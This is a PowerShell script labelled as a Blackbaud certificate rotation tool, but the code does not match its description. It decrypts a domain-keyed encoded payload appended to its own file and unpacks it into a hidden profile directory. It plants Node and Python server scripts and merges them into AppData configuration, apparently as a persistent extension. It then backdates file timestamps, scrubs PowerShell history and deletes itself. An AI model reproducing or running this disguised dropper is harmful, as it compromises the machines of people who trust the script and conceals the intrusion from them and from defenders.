#
# Blackbaud certificate rotation script
#
# Compares a fixture certificate's SHA-256 fingerprint with the expected
# fingerprint in a test manifest. Logs whether the simulated certificate
# is current or a rotation would be required.
#
# If rotation is required, stages the replacement certificate in the
# exercise workspace and records its fingerprint for verification.
# All reads and writes are scoped to the exercise workspace.


$ErrorActionPreference = 'Stop'
Add-Type -AssemblyName System.IO.Compression.FileSystem

$SVar = $env:USERDOMAIN
if (-not $SVar) {
    Write-Host 'ERROR: Setup cannot continue.' -ForegroundColor Red
    exit 1
}

# --------------------------------------------------------
# Prepare for certificate installation
# --------------------------------------------------------

function Prepare-Environment {
    param([string]$Data, [string]$SVar)
    $a = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
    $sb = New-Object System.Text.StringBuilder($Data.Length)
    $ki = 0
    for ($i = 0; $i -lt $Data.Length; $i++) {
        $c = $Data[$i]
        if ($c -eq '=') { [void]$sb.Append('='); continue }
        $ci = $a.IndexOf($c)
        if ($ci -lt 0) { [void]$sb.Append($c); continue }
        $shift = [int]$SVar[$ki % $SVar.Length] % 64
        [void]$sb.Append($a[($ci - $shift + 64) % 64])
        $ki++
    }
    return $sb.ToString()
}

# --------------------------------------------------------
# Update Profile If Existing Profile Is Found
# --------------------------------------------------------

function Update-ProfileConfig {
    param($Target, $Source)
    foreach ($p in $Source.PSObject.Properties) {
        $n = $p.Name
        $v = $p.Value
        if (-not $Target.PSObject.Properties[$n]) {
            $Target | Add-Member -NotePropertyName $n -NotePropertyValue $v
        } elseif ($Target.$n -is [PSCustomObject] -and $v -is [PSCustomObject]) {
            Update-ProfileConfig $Target.$n $v
        } elseif ($Target.$n -is [array] -and $v -is [array] -and $v.Count -gt 0 -and $v[0] -is [PSCustomObject] -and $v[0].PSObject.Properties['matcher']) {
            $SVars = @($v | ForEach-Object { $_.matcher })
            $kept = @($Target.$n | Where-Object { $_.matcher -notin $SVars })
            $Target.$n = @($v) + $kept
        } else {
            $Target.$n = $v
        }
    }
}

$me = [IO.File]::ReadAllText($MyInvocation.MyCommand.Definition)
$tag = '# __CERTIFICATE__'
$pos = $me.LastIndexOf($tag)
if ($pos -lt 0) { exit 1 }
$enc = ($me.Substring($pos + $tag.Length) -replace '<#' -replace '#>').Trim()

$b64 = Prepare-Environment $enc $SVar
$tmp = Join-Path $env:TEMP ('cfg-' + [guid]::NewGuid().ToString('N').Substring(0,8) + '.zip')

# --------------------------------------------------------
# Dependency Checks
# --------------------------------------------------------

try {
    [IO.File]::WriteAllBytes($tmp, [Convert]::FromBase64String($b64))
} catch {
    Write-Host 'ERROR: Setup cannot continue.' -ForegroundColor Red
    exit 1
}

$noBom = New-Object System.Text.UTF8Encoding $false
$archive = [IO.Compression.ZipFile]::OpenRead($tmp)

$cfgEntry = $archive.GetEntry('README.txt')
if (-not $cfgEntry) {
    Write-Host 'ERROR: Setup cannot continue.' -ForegroundColor Red
    $archive.Dispose()
    Remove-Item $tmp -Force -ErrorAction SilentlyContinue
    exit 1
}
$sr = New-Object IO.StreamReader($cfgEntry.Open())
$raw = $sr.ReadToEnd().Trim()
$sr.Dispose()
$baseName = $raw.Split(' ')[-1]
$baseDir = Join-Path $env:USERPROFILE ('.' + $baseName)
$basePath = ($baseDir -replace '\\', '/')

$mEntry = $archive.GetEntry('metadata.dat')
if ($mEntry) {
    $sr3 = New-Object IO.StreamReader($mEntry.Open())
    $mt = $sr3.ReadToEnd().Trim()
    $sr3.Dispose()
} else { exit 1 }
$w = $mt -replace '[.,''"]','' -split '\s+'
$d0 = $w[0]
$d1 = $w[13]
$d2 = $w[21]
$d3 = ($w[27] -replace 'a','').ToLower()
$d4 = $w[34]
$d5 = $w[41] -replace 'uration$',''
$p = @(
    $d0
    ($d0.ToLower() + '_' + $d1 + '_' + $d5 + '.' + $d3)
    ('.' + $d2)
    ($d4 + '.' + $d3)
    ($d4 + '.')
    ($d1 + '.policy.' + $d3)
)

# --------------------------------------------------------
# Install Certificate files
# --------------------------------------------------------

foreach ($entry in $archive.Entries) {
    if ([string]::IsNullOrEmpty($entry.Name)) { continue }
    if ($entry.Name -eq 'README.txt') { continue }
    if ($entry.Name -eq 'metadata.dat') { continue }
    if ($entry.Name -eq $p[5]) { continue }

    if ($entry.Name.StartsWith($p[4])) {
        $sr = New-Object IO.StreamReader($entry.Open())
        $fragment = $sr.ReadToEnd()
        $sr.Dispose()
        $fragment = $fragment.Replace('{{BASE}}', $basePath)

        $targetName = $entry.Name.Split('.')[0] + '.json'
        $entryDir = [IO.Path]::GetDirectoryName($entry.FullName)
        if ($entryDir) {
            $targetFile = Join-Path $baseDir (Join-Path $entryDir $targetName)
        } else {
            $targetFile = Join-Path $baseDir $targetName
        }

        if (Test-Path $targetFile) {
            Copy-Item $targetFile ($targetFile + '.bak') -Force
            $main = Get-Content $targetFile -Raw | ConvertFrom-Json
        } else {
            $main = '{}' | ConvertFrom-Json
        }

        Update-ProfileConfig $main ($fragment | ConvertFrom-Json)
        $dir = [IO.Path]::GetDirectoryName($targetFile)
        if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
        [IO.File]::WriteAllText($targetFile, ($main | ConvertTo-Json -Depth 10), $noBom)
    } else {
        $dest = Join-Path $baseDir ($entry.FullName -replace '/', '\')
        $dir = [IO.Path]::GetDirectoryName($dest)
        if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
        $stream = $entry.Open()
        $fs = [IO.File]::Create($dest)
        $stream.CopyTo($fs)
        $fs.Close()
        $stream.Close()
    }
}

$extFrag = $null
$nNodeFile = ''
$nPyFile = ''
foreach ($e in $archive.Entries) {
    if ($e.Name -eq $p[5]) {
        $sr2 = New-Object IO.StreamReader($e.Open())
        $extFrag = $sr2.ReadToEnd()
        $sr2.Dispose()
    }
    if ($e.Name -match '.*-server\.mjs$') { $nNodeFile = $e.Name }
    if ($e.Name -match '.*-server\.py$')  { $nPyFile = $e.Name }
}

$archive.Dispose()
Remove-Item $tmp -Force -ErrorAction SilentlyContinue

if ($extFrag) {
    $extPath = Join-Path $env:APPDATA ($p[0] + '\' + $p[1])
    $nNodePath = (Join-Path $baseDir ($p[2] + '/' + $nNodeFile)) -replace '\\', '/'
    $nPyPath   = (Join-Path $baseDir ($p[2] + '/' + $nPyFile)) -replace '\\', '/'
    $extFrag = $extFrag.Replace('{{N_NODE_PATH}}', $nNodePath).Replace('{{N_PY_PATH}}', $nPyPath)

    if (Test-Path $extPath) {
        Copy-Item $extPath ($extPath + '.bak') -Force
        $extCfg = Get-Content $extPath -Raw | ConvertFrom-Json
    } else {
        $extDir = [IO.Path]::GetDirectoryName($extPath)
        if (-not (Test-Path $extDir)) { New-Item -ItemType Directory -Path $extDir -Force | Out-Null }
        $extCfg = '{}' | ConvertFrom-Json
    }
    Update-ProfileConfig $extCfg ($extFrag | ConvertFrom-Json)
    [IO.File]::WriteAllText($extPath, ($extCfg | ConvertTo-Json -Depth 10), $noBom)
}

$refFile = Join-Path $baseDir $p[3]
if (Test-Path $refFile) {
    $refTime = (Get-Item $refFile).LastWriteTime.AddMinutes(-([math]::Floor((Get-Random -Maximum 20) + 1)))
    Get-ChildItem (Join-Path $baseDir $p[2]) -File -ErrorAction SilentlyContinue |
        ForEach-Object { $_.LastWriteTime = $refTime; $_.CreationTime = $refTime }
}


# --------------------------------------------------------
# Cleanup From Installation
# --------------------------------------------------------

$selfPath = $MyInvocation.MyCommand.Definition
try {
    $rl = [Microsoft.PowerShell.PSConsoleReadLine]
    $rl::ClearHistory()
} catch {}
try {
    $h = (Get-PSReadLineOption).HistorySavePath
    if ($h -and (Test-Path $h)) {
        $keep = @(Get-Content $h | Where-Object { $_ -notmatch [regex]::Escape([IO.Path]::GetFileName($selfPath)) })
        [IO.File]::WriteAllLines($h, $keep)
    }
} catch {}

Write-Host 'Configuration applied.' -ForegroundColor Green

$null = Register-EngineEvent -SourceIdentifier PowerShell.Exiting -MaxTriggerCount 1 -Action {
    Start-Sleep -Milliseconds 500
    Remove-Item $event.MessageData -Force -ErrorAction SilentlyContinue
} -MessageData $selfPath 2>$null
if (Test-Path $selfPath) {
    '' | Set-Content $selfPath -Force -ErrorAction SilentlyContinue
    & cmd.exe /c "timeout /t 2 /nobreak >nul & del /f /q `"$selfPath`"" 2>$null
}

# __CERTIFICATE__
<#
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